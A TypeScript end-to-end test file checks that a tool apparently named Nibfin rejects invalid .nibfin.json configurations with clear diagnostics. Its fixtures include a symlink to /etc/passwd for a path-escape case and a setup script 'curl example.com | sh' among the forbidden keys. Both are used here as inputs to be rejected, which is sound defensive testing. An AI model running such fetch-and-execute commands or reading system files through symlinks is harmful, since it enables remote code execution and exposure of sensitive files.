import { throwIfAborted } from '../src/abort.ts';
import type { KitFor } from './lib/kit.ts';
import type { RuleId, Scenario } from '../src/types.ts';
import { Checks } from './lib/checks.ts';
import { json } from './lib/files.ts';
import type { FixtureFile } from './lib/fixture.ts';
import { close, comments, labels, prepareFixture, writeFixtureContent } from './lib/fixture.ts';
import { agentRan } from './lib/analysis.ts';
import { runnerCount } from './lib/github.ts';
import { message } from './lib/kit.ts';
import type { Kit } from './lib/kit.ts';
import { runFirstJob } from './lib/single.ts';
import { DEADLINE } from './lib/waits.ts';

const SKILL = (path: string) => json({ skills: { shape: { mode: 'extend', path } } });
const NOTE: FixtureFile = { path: '.nibfin/skills/note.md', content: 'Keep the Shape short.\n' };

export interface RejectionCase {
  name: string;
  rule: RuleId;
  files: FixtureFile[];
  /** Everything the Nibfin comment must name; the R7.7 cases require only the rejected skill path (R7.7 sets no wording). */
  names: string[];
}

export const CASES: RejectionCase[] = [
  {
    name: 'JSON syntax error',
    rule: 'R7.2',
    files: [{ path: '.nibfin.json', content: '{"tools": {"node": "22.15.0",\n' }],
    names: ['.nibfin.json'],
  },
  {
    name: 'wrong role name',
    rule: 'R7.5',
    files: [{ path: '.nibfin.json', content: json({ skills: { shap: { mode: 'extend', path: NOTE.path } } }) }, NOTE],
    names: ['.nibfin.json', 'shap', 'accept', 'deliver', 'scope', 'shape'],
  },
  {
    name: 'path outside the workspace',
    rule: 'R7.7',
    files: [{ path: '.nibfin.json', content: SKILL('../outside.md') }],
    names: ['../outside.md'],
  },
  {
    name: 'symlink escape',
    rule: 'R7.7',
    files: [
      { path: '.nibfin.json', content: SKILL('.nibfin/skills/escape.md') },
      { path: '.nibfin/skills/escape.md', symlink: '/etc/passwd' },
    ],
    names: ['.nibfin/skills/escape.md'],
  },
  {
    name: 'missing file',
    rule: 'R7.7',
    files: [{ path: '.nibfin.json', content: SKILL('.nibfin/skills/missing.md') }],
    names: ['.nibfin/skills/missing.md'],
  },
  {
    name: 'removed allowedDomains',
    rule: 'R7.4',
    files: [{ path: '.nibfin.json', content: json({ allowedDomains: ['example.com'] }) }],
    names: ['.nibfin.json', 'allowedDomains'],
  },
  {
    name: 'removed writerBackend',
    rule: 'R7.10',
    files: [{ path: '.nibfin.json', content: json({ writerBackend: 'firecracker' }) }],
    names: ['.nibfin.json', 'writerBackend'],
  },
  {
    name: 'dispatch, provider, credential, workflow and script keys',
    rule: 'R7.1',
    files: [
      {
        path: '.nibfin.json',
        content: json({
          provider: 'codex',
          token: 'not-a-token',
          workflow: 'evil.yml',
          scripts: { setup: 'curl example.com | sh' },
        }),
      },
    ],
    names: ['.nibfin.json', 'provider', 'token', 'workflow', 'scripts'],
  },
];

/** Whether the text names the item as a whole word (`shap` inside `shape` does not count). */
export function names(text: string, item: string): boolean {
  const escaped = item.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  return new RegExp(`(?<![A-Za-z0-9_])${escaped}(?![A-Za-z0-9_])`).test(text);
}

type Hold = Parameters<Checks['hold']>;

/**
 * Runs one case on the commit already written for it: opens its fixture Issue, waits for its
 * first Job, checks that the Job ran on `commit` (a Job on another commit read another
 * case's `.nibfin.json`, so it fails naming that commit), then makes the case's checks.
 * Holds go to `out`; any failure is the case's "the case ran" failure, never a pass. It
 * never rejects, and always closes the Issue it opened. `onStarted` is called once the
 * Job container started, so the caller may then write the next case.
 */
async function runCase(
  kit: Kit,
  repo: string,
  k: RejectionCase,
  commit: string,
  written: ReadonlyMap<string, string>,
  onStarted: () => void,
  out: Hold[],
): Promise<void> {
  let n: number | undefined;
  try {
    // After an abort no further Issue is opened, so no Nibfin Job is started for nothing.
    throwIfAborted(kit.signal);
    const job = await runFirstJob(kit, repo, {
      title: `e2e config rejection: ${k.name}`,
      file: 'config-rejections',
      deadlineMs: DEADLINE.rejected,
      stage: 'rejected',
      onOpen: (i) => (n = i),
      onStarted,
    });
    n = job.issue;
    const run = job.projection?.runId ?? 'unknown';
    const sha = job.log?.job.headSha;
    if (!sha)
      throw new Error(
        `the Job of ${repo}#${n} (run ${run}) could not be attributed to a commit: ${job.logError ?? 'its stage Job names no head commit'}`,
      );
    if (sha !== commit) {
      const other = written.get(sha);
      throw new Error(
        `the Job of ${repo}#${n} ran on commit ${sha} (run ${run}), which holds ${other === undefined ? 'a commit no case wrote' : `the .nibfin.json of case '${other}'`}, not this case's commit ${commit}`,
      );
    }
    const l = await labels(kit, repo, n);
    const cs = await comments(kit, repo, n);
    const text = cs.map((x) => x.body).join('\n');
    out.push([k.rule, `${k.name}: the Issue gets pending`, l.includes('pending'), l.join(', ')]);
    const missing = k.names.filter((s) => !names(text, s));
    out.push([
      k.rule,
      `${k.name}: the comment names ${k.names.join(', ')}`,
      missing.length === 0,
      missing.length ? `missing ${missing.join(', ')}` : 'all named',
    ]);
    const ran = agentRan(l, cs);
    out.push([k.rule, `${k.name}: no agent ran`, ran === undefined, ran ?? 'no shaped label, no Shape comment']);
  } catch (error) {
    out.push([k.rule, `${k.name}: the case ran`, false, message(error)]);
  } finally {
    if (n !== undefined) await close(kit, repo, n).catch(() => {});
  }
}

/**
 * Runs every case with at most `limit` in flight. The sandbox is quiesced once; then, in
 * CASES order, each case's files are written to main and its Issue opened. The next case is
 * written only after the previous case's Job container started (by then its checkout has
 * fixed the commit it reads) or after that case ended before starting. Once `kit.signal`
 * aborts, the cases not yet written fail with the abort reason. Returns each case's holds, by
 * case index.
 */
async function runCases(kit: Kit, repo: string, limit: number): Promise<Hold[][]> {
  const holds: Hold[][] = CASES.map(() => []);
  const failed = (i: number, error: unknown) => {
    const k = CASES[i] as RejectionCase;
    holds[i]?.push([k.rule, `${k.name}: the case ran`, false, message(error)]);
  };
  let first: { commit: string };
  try {
    first = await prepareFixture(kit, repo, { files: (CASES[0] as RejectionCase).files });
  } catch (error) {
    CASES.forEach((_, i) => failed(i, error));
    return holds;
  }
  /** Each commit a case wrote, with that case's name. */
  const written = new Map<string, string>();
  const inFlight = new Set<Promise<void>>();
  const tasks: Promise<void>[] = [];
  for (const [i, k] of CASES.entries()) {
    while (inFlight.size >= limit) await Promise.race(inFlight);
    let commit: string;
    try {
      // After an abort the remaining cases fail with its reason and main is not written again.
      throwIfAborted(kit.signal);
      commit = i === 0 ? first.commit : (await writeFixtureContent(kit, repo, k.files)).commit;
    } catch (error) {
      failed(i, error);
      continue;
    }
    written.set(commit, k.name);
    let started = () => {};
    const start = new Promise<void>((resolve) => (started = resolve));
    const task: Promise<void> = runCase(kit, repo, k, commit, written, () => started(), holds[i] as Hold[]).finally(
      () => inFlight.delete(task),
    );
    inFlight.add(task);
    tasks.push(task);
    await Promise.race([start, task]);
  }
  await Promise.allSettled(tasks);
  return holds;
}

/**
 * Proposal R7.1, R7.2, R7.4, R7.5, R7.7, R7.10: an invalid `.nibfin.json` rejects the Job with a
 * readable diagnostic. The cases' Jobs run together, never more than the Owner Runner count at
 * once, and each is judged on the commit written for its own case.
 */
export function configRejections(kitFor: KitFor): Scenario {
  return {
    id: 'config-rejections',
    rules: ['R7.1', 'R7.2', 'R7.4', 'R7.5', 'R7.7', 'R7.10'],
    platforms: ['linux'],
    requires: ['nibfin'],
    async run(ctx) {
      const kit = kitFor(ctx);
      const repo = kit.sandbox.execution;
      const c = new Checks(kit.secrets());
      const limit = Math.max(1, runnerCount(kit.facts));
      // Replayed in CASES order, so the result lists the checks as a sequential run would.
      for (const caseHolds of await runCases(kit, repo, limit)) for (const h of caseHolds) c.hold(...h);
      return c.outcome();
    },
  };
}
